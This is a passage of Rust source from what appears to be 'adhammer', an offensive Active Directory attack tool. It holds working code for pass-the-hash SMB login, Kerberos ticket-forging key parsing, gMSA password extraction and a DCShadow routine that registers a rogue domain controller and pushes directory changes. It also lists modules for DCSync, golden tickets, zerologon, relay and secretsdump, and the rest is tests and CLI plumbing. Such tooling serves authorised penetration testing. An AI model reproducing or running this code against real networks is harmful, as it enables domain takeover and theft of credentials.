            let err = resolve_secret(value, "ADHAMMER_UNUSED").unwrap_err();
            assert!(format!("{err:#}").contains("invalid environment-variable reference"));
        }
    }

    #[test]
    fn empty_env_falls_through_to_prompt_or_empty() {
        std::env::remove_var("ADHAMMER_TEST_MISSING");
        // Under `cargo test` stdin is not a TTY, so the prompt path is skipped
        // and we get the empty-string fallback. This documents the CI/non-TTY behaviour.
        let got = resolve_secret("", "ADHAMMER_TEST_MISSING").unwrap();
        assert_eq!(got.expose_secret(), "");
    }

    #[test]
    fn file_ref_reads_and_trims_trailing_newline() {
        let dir = std::env::temp_dir().join("adhammer_resolve_secret_tests");
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("pw.txt");
        let mut f = std::fs::File::create(&path).unwrap();
        f.write_all(b"hunter2\r\n").unwrap();
        drop(f);
        let arg = format!("@file:{}", path.display());
        let got = resolve_secret(&arg, "ADHAMMER_UNUSED").unwrap();
        assert_eq!(got.expose_secret(), "hunter2");
        let _ = std::fs::remove_file(&path);
    }

    #[test]
    fn file_ref_missing_file_is_an_error() {
        let err = resolve_secret("@file:/no/such/adhammer/pw.txt", "ADHAMMER_UNUSED").unwrap_err();
        let msg = format!("{err:#}");
        assert!(
            msg.contains("read password file"),
            "unexpected error: {msg}"
        );
    }

    #[test]
    fn json_wrapper_strips_all_json_flags() {
        let got = args_without_json(vec![
            "attack".into(),
            "--json".into(),
            "icpr-esc1".into(),
            "--json".into(),
            "--ca".into(),
            "TEST-CA".into(),
        ]);
        assert_eq!(got, vec!["attack", "icpr-esc1", "--ca", "TEST-CA"]);
    }

    #[test]
    fn merged_output_preserves_stdout_and_stderr() {
        let got = merge_output(b"hello\n", b"warn\n");
        assert_eq!(got, "hello\nwarn");
    }
}

/// Parse an NT hash from `--nt-hash` (accepts bare 32-hex or `LM:NT`).
pub(crate) fn parse_nt_hash(s: &str) -> Result<[u8; 16]> {
    let hex_str = s.rsplit(':').next().unwrap_or(s).trim();
    let raw = hex::decode(hex_str).context("--nt-hash must be hex")?;
    anyhow::ensure!(
        raw.len() == 16,
        "--nt-hash must be a 32-hex NT hash (got {} bytes)",
        raw.len()
    );
    Ok(raw.try_into().unwrap())
}

/// Parse a ticket-forging key: a 16-byte NT hash (32 hex) for RC4, else a 32-byte AES256 key.
pub(crate) fn parse_forge_key(s: &str, rc4: bool) -> Result<Vec<u8>> {
    let raw = hex::decode(s.trim()).context("forge key must be hex")?;
    let want = if rc4 { 16 } else { 32 };
    anyhow::ensure!(
        raw.len() == want,
        "expected a {}-hex {} key, got {} hex",
        want * 2,
        if rc4 { "RC4/NT-hash" } else { "AES256" },
        raw.len() * 2
    );
    Ok(raw)
}

/// SMB login with either a password or an NT hash (pass-the-hash).
pub(crate) async fn smb_login(
    smb: &mut smb2_client::SmbClient,
    host: &str,
    domain: &str,
    user: &str,
    password: &adhammer_core::SecretString,
    nt_hash: &Option<adhammer_core::SecretString>,
) -> Result<()> {
    match nt_hash {
        Some(h) => {
            let nt = parse_nt_hash(h.expose_secret())?;
            smb.login_hash(host, domain, user, &nt).await?;
        }
        None => {
            anyhow::ensure!(!password.is_empty(), "provide --password or --nt-hash");
            smb.login(host, domain, user, password.expose_secret())
                .await?;
        }
    }
    Ok(())
}

// fn exec_cmd moved to attacks::exec_pack in arch-0.

// fn wmiexec_cmd moved to attacks::exec_pack in arch-0.

// fn atexec_cmd moved to attacks::exec_pack in arch-0.

// fn secretsdump moved to attacks::secretsdump in arch-0.

// fn print_lsa_secret moved to attacks::secretsdump in arch-0.

// fn esc1 moved to attacks::esc1 in arch-0.

// fn golden moved to attacks::golden in arch-0.

// fn silver moved to attacks::silver in arch-0.

// fn pth + fn looks_like_ip moved to attacks::ptt in arch-0.

// fn gmsa moved to attacks::gmsa in arch-0.

// fn laps moved to attacks::laps in arch-0.

// fn winrm_exec moved to attacks::winrm_exec in arch-0.

// fn dnsenum moved to `enums::dns` in arch-0.

/// Extract the CurrentPassword bytes from an MSDS-MANAGEDPASSWORD_BLOB (MS-ADTS §2.2.19).
pub(crate) fn parse_managed_password_blob(b: &[u8]) -> Option<Vec<u8>> {
    if b.len() < 16 {
        return None;
    }
    let cur_off = u16::from_le_bytes([b[8], b[9]]) as usize; // CurrentPasswordOffset
    let prev_off = u16::from_le_bytes([b[10], b[11]]) as usize; // PreviousPasswordOffset (0 = none)
    let end = if prev_off > cur_off {
        prev_off
    } else {
        b.len()
    };
    let pw = b.get(cur_off..end)?;
    // The password buffer is a fixed 256-byte WCHAR[128]; hash exactly those bytes.
    Some(pw.get(..256).unwrap_or(pw).to_vec())
}

// fn coerce moved to attacks::coerce in arch-0.

// fn abuse moved to attacks::abuse in arch-0.

// fn spray moved to `attacks::spray` in arch-0.
// fn lsa moved to attacks::lsa in arch-0.

// fn samr moved to attacks::samr in arch-0.

// SERVICES + GREETERS constants moved to `enums::net` in arch-0.

// RelayAction + RelayArgs+ RelayTarget + fn relay + relay_one + relay_esc8 + relay_icpr + pem_wrap moved to attacks::relay in arch-0.

// fn netenum + service probes (probe_port/deep_check/connect/read_some/ftp_anon/smtp_vrfy/redis_unauth/rpc_surface/vnc_noauth/winrm_probe/rsync_modules/mysql_probe/mssql_prelogin/parse_prelogin/dns_check/dns_version_bind/dns_axfr/nfs_showmount/rpc_call/rpc_frame/rpc_recv/parse_exports/snmp_public/snmp_get_sysdescr/snmp_first_octet_string/ber/ber_seq/expand_targets/is_esc8_response/esc8_probe) + SERVICES/GREETERS + net_tests moved to `enums::net` in arch-0.

// fn esc_registry_scan moved to `enums::esc_registry` in arch-0.

// fn zerologon moved to `attacks::zerologon` in arch-0.
// fn posture_scan moved to `enums::posture` in arch-0.

// fn adcsenum moved to `enums::adcs` in arch-0.

// fn esc_registry_probe moved to `attacks::scan` (private helper) in arch-0.

// fn scan + `config(&ScanArgs)` moved to `attacks::scan` in arch-0.

// fn badsuccessor moved to `attacks::badsuccessor` in arch-0.
// fn esc4 moved to `attacks::esc4` in arch-0.
// fn shadowcred moved to attacks::shadowcred in arch-0.

/// `attack dcshadow` — enumerate accounts that already hold DCSync replication rights
/// (Replicating Directory Changes All / In Filtered Set / Get Changes). Every principal on
/// this list can already dump secrets — and every non-Tier-0 principal on it is a straight
/// path to Domain Admin.
///
/// Prep / cleanup register (and remove) a rogue nTDSDSA object; `--drsuapi --push` fires the
/// full DCShadow modification against a target object via `IDL_DRSReplicaAdd` +
/// `IDL_DRSAddEntry` (WS-2 1.4.1). The LDAP-path prep is kept as a fallback for
/// ≤ Server 2016 forests — dead on 2019+ per the system-owned attribute hardening.
async fn dcshadow(mut a: DcshadowArgs) -> Result<()> {
    // Resolve secrets once (LDAP bind + DRSUAPI bind share the same password).
    a.scan.auth.password = resolve_secret(&a.scan.auth.password, "ADHAMMER_PASSWORD")?;

    // --drsuapi --push takes precedence: full modify against a target object.
    if a.drsuapi && a.push {
        let drs = build_drs_auth(&a)?;
        let target = a
            .target
            .as_deref()
            .ok_or_else(|| anyhow::anyhow!("--push requires --target <DN>"))?;
        let rogue_dsa = a
            .rogue_dsa
            .as_deref()
            .ok_or_else(|| anyhow::anyhow!("--push requires --rogue-dsa <dns-name>"))?;
        let attr_typ = parse_attr_typ(&a)?;
        let value = parse_push_value(&a)?;

        // Derive the target NC from the target DN: the DC=… suffix.
        let dst_nc = target
            .split(',')
            .filter(|c| c.trim_start().to_ascii_lowercase().starts_with("dc="))
            .collect::<Vec<_>>()
            .join(",");
        if dst_nc.is_empty() {
            anyhow::bail!("--target must contain at least one DC= component to derive the NC");
        }

        dcshadow::drsuapi_push(&drs, &dst_nc, rogue_dsa, target, attr_typ, value).await?;
        ui::ok(&format!(
            "DCShadow push landed: {target} attr=0x{attr_typ:08x} via rogue DSA {rogue_dsa}"
        ));
        ui::note("Verify: read the attribute back (e.g. `Get-ADUser -Filter …`) on the DC");
        return Ok(());
    }

    // Prep — LDAP path by default; --drsuapi flips to IDL_DRSAddEntry.
    if let Some(name) = a.prep.as_deref() {
        use adhammer_collector::Collector;
        let mut coll = Collector::connect(&attacks::scan::config(&a.scan)).await?;
        let (dns, path) = if a.drsuapi {
            let drs = build_drs_auth(&a)?;
            (
                dcshadow::drsuapi_prep(&mut coll, &drs, name, &a.site).await?,
                "DRSUAPI (IDL_DRSAddEntry opnum 17)",
            )
        } else {
            (
                dcshadow::prep(&mut coll, name, &a.site).await?,
                "LDAP (≤2016)",
            )
        };
        ui::ok(&format!(
            "DCShadow prep registered rogue nTDSDSA via {path}"
        ));
        ui::field_err("Server", &dns.server_dn);
        ui::field_err("NTDS  ", &dns.ntds_dn);
        ui::note(&format!(
            "    Cleanup: `attack dcshadow --cleanup {name} --site {}`",
            a.site
        ));
        return Ok(());
    }
    if let Some(name) = a.cleanup.as_deref() {
        use adhammer_collector::Collector;
        let mut coll = Collector::connect(&attacks::scan::config(&a.scan)).await?;
        dcshadow::cleanup(&mut coll, name, &a.site).await?;
        ui::ok(&format!(
            "DCShadow cleanup removed rogue nTDSDSA '{name}' under site '{}'",
            a.site
        ));
        return Ok(());
    }
    use adhammer_graph::ControlPrimitive as P;
    let snap = Collector::connect(&attacks::scan::config(&a.scan))
        .await?
        .collect()
        .await?;
    let graph = adhammer_graph::ControlGraph::build(&snap);
    let mut who = Vec::new();
    for kind in [
        P::DcsyncGetChanges,
        P::DcsyncGetChangesAll,
        P::DcsyncGetChangesFiltered,
    ] {
        for (src, dst) in graph.direct_edges_to_tier0(kind.into()) {
            who.push((src, dst, kind));
        }
    }
    if who.is_empty() {
        ui::header_err("DCShadow-capable principals");
        ui::note("  (none found — no principal outside Tier-0 holds replication rights)");
    } else {
        ui::header_err(&format!("DCShadow-capable principals ({})", who.len()));
        let rows: Vec<Vec<String>> = who
            .iter()
            .map(|(src, dst, kind)| vec![src.to_string(), dst.to_string(), kind.name().to_string()])
            .collect();
        ui::table(&["source", "→ target", "primitive"], &rows);
        ui::note("");
        ui::note(
            "These already have DCSync. Each is a shortcut to DA — running `attack dcsync --user krbtgt`",
        );
        ui::note("as any of them dumps the whole domain without a lateral move.");
    }
    Ok(())
}

// DCShadow --drsuapi helpers.

/// Build a `DrsAuth` from the DcshadowArgs. `--drs-host` and `--drs-domain` are
/// required in DRSUAPI mode; `user` and `password` come from the LDAP auth block
/// (same credentials for both bindings, which is the DCShadow-usual case: DA).
fn build_drs_auth(a: &DcshadowArgs) -> Result<dcshadow::DrsAuth> {
    let host = a
        .drs_host
        .as_deref()
        .ok_or_else(|| anyhow::anyhow!("--drsuapi requires --drs-host <dns-name-or-ip>"))?;
    let domain = a
        .drs_domain
        .as_deref()
        .ok_or_else(|| anyhow::anyhow!("--drsuapi requires --drs-domain <NETBIOS>"))?;
    Ok(dcshadow::DrsAuth {
        host: host.to_string(),
        domain: domain.to_string(),
        user: a.scan.auth.user.clone(),
        password: a.scan.auth.password.clone(),
    })
}

/// Parse `--attr` — accepts decimal or hex (`0x…`) as a raw ATTRTYP.
fn parse_attr_typ(a: &DcshadowArgs) -> Result<u32> {
    let s = a
        .attr
        .as_deref()
        .ok_or_else(|| anyhow::anyhow!("--push requires --attr <ATTRTYP>"))?;
    let s = s.trim();
    let n = if let Some(hex) = s.strip_prefix("0x").or_else(|| s.strip_prefix("0X")) {
        u32::from_str_radix(hex, 16)
    } else {
        s.parse::<u32>()
    };
    n.map_err(|_| anyhow::anyhow!("--attr must be an integer or 0x-hex ATTRTYP, got {s:?}"))
}

/// Parse `--value` or `--value-hex`. Exactly one must be set.
fn parse_push_value(a: &DcshadowArgs) -> Result<Vec<u8>> {
    match (a.value.as_deref(), a.value_hex.as_deref()) {
        (Some(_), Some(_)) => {
            anyhow::bail!("pass either --value or --value-hex, not both")
        }
        (Some(v), None) => Ok(v.as_bytes().to_vec()),
        (None, Some(h)) => {
            hex::decode(h.trim()).map_err(|e| anyhow::anyhow!("--value-hex parse: {e}"))
        }
        (None, None) => anyhow::bail!("--push requires --value <text> or --value-hex <bytes>"),
    }
}

// fn check_adcs moved to `checks::adcs` in arch-0.

// EscVariant + IcprEsc1Args + fn icpr_esc1 moved to attacks::icpr_esc1 in arch-0.

// fn unconstrained moved to `attacks::unconstrained` in arch-0.
// fn roast moved to `attacks::roast` in arch-0.

#[cfg(test)]
mod managed_pw_blob_tests {
    use super::parse_managed_password_blob;

    #[test]
    fn managed_password_blob_extracts_current() {
        let mut b = vec![1, 0, 0, 0]; // version + reserved
        b.extend_from_slice(&0u32.to_le_bytes()); // length
        b.extend_from_slice(&16u16.to_le_bytes()); // CurrentPasswordOffset
        b.extend_from_slice(&0u16.to_le_bytes()); // PreviousPasswordOffset = none
        b.extend_from_slice(&0u16.to_le_bytes()); // QueryPasswordInterval
        b.extend_from_slice(&0u16.to_le_bytes()); // UnchangedPasswordInterval
        b.extend_from_slice(&[0xAB; 256]); // CurrentPassword
        let pw = parse_managed_password_blob(&b).unwrap();
        assert_eq!(pw.len(), 256);
        assert!(pw.iter().all(|&x| x == 0xAB));
    }
}

// WS-INT-VVV (1.4.7) — interactive session auto-forces `-vvv` unless `--quiet-interactive`.
#[cfg(test)]
mod ws_int_vvv_tests {
    use super::{build_tracing_filter, effective_interactive_verbosity};

    #[test]
    fn interactive_no_subcommand_forces_trace() {
        // Bare `adhammer` (no subcommand, no --quiet-interactive, no -v) → trace (3).
        assert_eq!(effective_interactive_verbosity(true, false, 0), 3);
    }

    #[test]
    fn quiet_interactive_opts_out() {
        // `adhammer --quiet-interactive` → honor user verbosity (0 = default warn).
        assert_eq!(effective_interactive_verbosity(true, true, 0), 0);
    }

    #[test]
    fn subcommand_path_unaffected() {
        // `adhammer scan …` → subcommand path stays at user verbosity, no auto-trace.
        assert_eq!(effective_interactive_verbosity(false, false, 0), 0);
        assert_eq!(effective_interactive_verbosity(false, false, 1), 1);
        assert_eq!(effective_interactive_verbosity(false, true, 2), 2);
    }

    #[test]
    fn user_verbosity_wins_when_higher_than_forced() {
        // `adhammer -vvv` (or higher counts) → user's explicit request wins.
        assert_eq!(effective_interactive_verbosity(true, false, 3), 3);
        assert_eq!(effective_interactive_verbosity(true, false, 5), 5);
    }

    #[test]
    fn interactive_forced_filter_reaches_trace_level_for_adhammer() {
        // Sanity — the verbosity=3 branch of build_tracing_filter must emit a filter that
        // includes `adhammer=trace`. Guards against a future refactor silently dropping trace.
        let f = build_tracing_filter(3, false);
        let repr = format!("{f}");
        assert!(
            repr.contains("adhammer=trace"),
            "expected `adhammer=trace` in filter, got: {repr}"
        );
        // `ldap3` must stay pinned at warn even at trace (credential-in-payload rule).
        assert!(
            repr.contains("ldap3=warn"),
            "expected `ldap3=warn` (credential-payload pin), got: {repr}"
        );
    }
}

#[cfg(test)]
mod quickstart_tests {
    use super::*;
    use clap::CommandFactory;

    #[test]
    fn root_help_carries_quickstart() {
        let help = Cli::command().render_long_help().to_string();
        assert!(
            help.contains("QUICKSTART"),
            "after_help quickstart missing from root --help"
        );
        assert!(
            help.contains("adhammer run --domain"),
            "black-box recipe missing"
        );
        assert!(help.contains("attack roast"), "attack recipe missing");
    }

    #[test]
    fn privileged_bind_hint_appends_only_on_permission_error() {
        let eacces = anyhow::anyhow!("bind 445: permission denied (os error 13)");
        let hinted = privileged_bind_hint(eacces, "SMB capture listener on :445");
        let s = format!("{hinted:#}");
        assert!(s.contains("[hint]"), "expected privilege hint, got: {s}");
        assert!(s.contains("setcap"), "expected setcap remedy, got: {s}");
        // A non-privilege error is passed through unchanged (no hint noise).
        let refused = anyhow::anyhow!("connection refused (os error 111)");
        let passthrough = privileged_bind_hint(refused, "x");
        assert!(!format!("{passthrough:#}").contains("[hint]"));
    }

    #[test]
    fn examples_flag_parses() {
        let cli = Cli::try_parse_from(["adhammer", "--examples"]).unwrap();
        assert!(cli.examples);
    }

    #[test]
    fn completions_generate_for_every_shell() {
        use clap_complete::Shell;
        for sh in [
            Shell::Bash,
            Shell::Zsh,
            Shell::Fish,
            Shell::PowerShell,
            Shell::Elvish,
        ] {
            let mut buf: Vec<u8> = Vec::new();
            clap_complete::generate(sh, &mut Cli::command(), "adhammer", &mut buf);
            let s = String::from_utf8(buf).expect("utf8 completion script");
            assert!(!s.is_empty(), "{sh:?} completion is empty");
            assert!(s.contains("adhammer"), "{sh:?} completion missing bin name");
        }
    }

    #[test]
    fn completions_subcommand_parses() {
        let cli = Cli::try_parse_from(["adhammer", "completions", "bash"]).unwrap();
        assert!(matches!(cli.cmd, Some(Command::Completions(_))));
    }

    #[test]
    fn man_page_renders() {
        let mut buf: Vec<u8> = Vec::new();
        clap_mangen::Man::new(Cli::command())
            .render(&mut buf)
            .unwrap();
        let s = String::from_utf8(buf).unwrap();
        assert!(s.contains(".TH"), "missing roff title header");
        assert!(s.contains("adhammer"), "missing bin name");
    }
}

/// 1.5.3 audit Dc1: dead helper whose ONLY purpose is compile-time enforcement.
/// The match is exhaustive on `AttackCmd`, so adding a new variant to that enum
/// without adding an arm here is a compile error — which forces the coder to
/// update `ATTACK_CMD_VARIANT_COUNT` and the README literal counts below.
#[cfg(test)]
fn _attack_cmd_variant_count_check(cmd: &AttackCmd) -> usize {
    match cmd {
        AttackCmd::Roast(_) => 1,
        AttackCmd::Spray(_) => 1,
        AttackCmd::Abuse(_) => 1,
        AttackCmd::Coerce(_) => 1,
        AttackCmd::Zerologon(_) => 1,
        AttackCmd::Rbcd(_) => 1,
        AttackCmd::Constrained(_) => 1,
        AttackCmd::Asktgt(_) => 1,
        AttackCmd::Pre2k(_) => 1,
        AttackCmd::Dcsync(_) => 1,
        AttackCmd::Capture(_) => 1,
        AttackCmd::Poison(_) => 1,
        AttackCmd::Relay(_) => 1,
        AttackCmd::Exec(_) => 1,
        AttackCmd::Atexec(_) => 1,
        AttackCmd::Wmiexec(_) => 1,
        AttackCmd::Secretsdump(_) => 1,
        AttackCmd::RelayListen(_) => 1,
        AttackCmd::NtdsOffline(_) => 1,
        AttackCmd::Gmsa(_) => 1,
        AttackCmd::Laps(_) => 1,
        AttackCmd::Winrm(_) => 1,
        AttackCmd::Esc1(_) => 1,
        AttackCmd::Esc17(_) => 1,
        AttackCmd::Forge(_) => 1,
        AttackCmd::IcprEsc1(_) => 1,
        AttackCmd::Golden(_) => 1,
        AttackCmd::Diamond(_) => 1,
        AttackCmd::Unpac(_) => 1,
        AttackCmd::DpapiMasterKey(_) => 1,
        AttackCmd::Silver(_) => 1,
        AttackCmd::Ptt(_) => 1,
        AttackCmd::Unconstrained(_) => 1,
        AttackCmd::Badsuccessor(_) => 1,
        AttackCmd::Esc4(_) => 1,
        AttackCmd::Shadowcred(_) => 1,
        AttackCmd::Dcshadow(_) => 1,
        AttackCmd::Mssql(_) => 1,
        AttackCmd::Dns(_) => 1,
    }
}

#[cfg(test)]
mod readme_drift_tests {
    /// 1.5.3 audit Dc1: the README's method-count literals used to drift from the wired
    /// enum surface (README claimed `attack (34)` while `enum AttackCmd` carried 36
    /// variants). This test pins them together and fails whenever they disagree, so a
    /// future contributor cannot bump the enum without also bumping the docs.
    ///
    /// Compile-time half of the guard: `_attack_cmd_variant_count_check` above matches
    /// exhaustively on `AttackCmd`, so adding a variant without touching this file is a
    /// build failure. Runtime half: the counts are introspected from the live clap tree
    /// (not hard-coded), so the README can never silently drift from the real surface —
    /// the way `attack (38)` did through 1.7.0/1.7.1 while the wired surface was 37.
    #[test]
    fn readme_attack_count_matches_wired_variants() {
        use clap::CommandFactory;

        // Visible, invocable leaf subcommands of a command (clap's auto `help` and any
        // `#[command(hide = true)]` verb excluded).
        fn visible(c: &clap::Command) -> usize {
            c.get_subcommands()
                .filter(|s| !s.is_hide_set() && s.get_name() != "help")
                .count()
        }

        let cmd = super::Cli::command();
        // Attack verbs the user actually sees (hidden relay-listen / ntds-offline out).
        let attack = cmd.find_subcommand("attack").map(visible).unwrap_or(0);
        // Total invocable methods: a group contributes its visible leaf verbs, a leaf
        // top-level command contributes 1.
        let total: usize = cmd
            .get_subcommands()
            .filter(|s| !s.is_hide_set() && s.get_name() != "help")
            .map(|s| visible(s).max(1))
            .sum();

        let readme = include_str!("../../README.md");
        assert!(
            readme.contains(&format!("attack ({attack})")),
            "README `attack (N)` drifted from the wired AttackCmd surface; expected `attack ({attack})`."
        );
        assert!(
            readme.contains(&format!("## CLI methods ({total})")),
            "README `## CLI methods (N)` heading drifted; expected `## CLI methods ({total})` (computed from the clap tree)."
        );
        assert!(
            readme.contains(&format!("#cli-methods-{total}")),
            "README sidebar anchor `#cli-methods-N` drifted; expected `#cli-methods-{total}`."
        );
    }
}
